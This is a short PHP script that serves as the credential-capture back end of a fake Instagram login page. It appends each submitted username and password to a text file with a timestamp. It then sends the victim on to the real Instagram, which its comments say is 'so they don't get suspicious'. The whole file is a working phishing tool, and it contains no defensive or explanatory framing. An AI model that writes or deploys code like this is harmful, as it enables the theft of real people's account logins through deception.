<?php
// The name of the file where we will save the credentials
$filename = "creds.txt";

// Get the data from the POST request
$username = $_POST['username'];
$password = $_POST['password'];

// Add a timestamp to know when they logged in
$date = date('F j, Y, g:i a');

// Format the data nicely
$credentials = "Username: $username | Password: $password | Date: $date\n";

// Open the file for writing (create it if it doesn't exist)
file_put_contents($filename, $credentials, FILE_APPEND);

// Redirect the user back to the real Instagram so they don't get suspicious
header("Location: https://www.instagram.com/");
exit();
?>
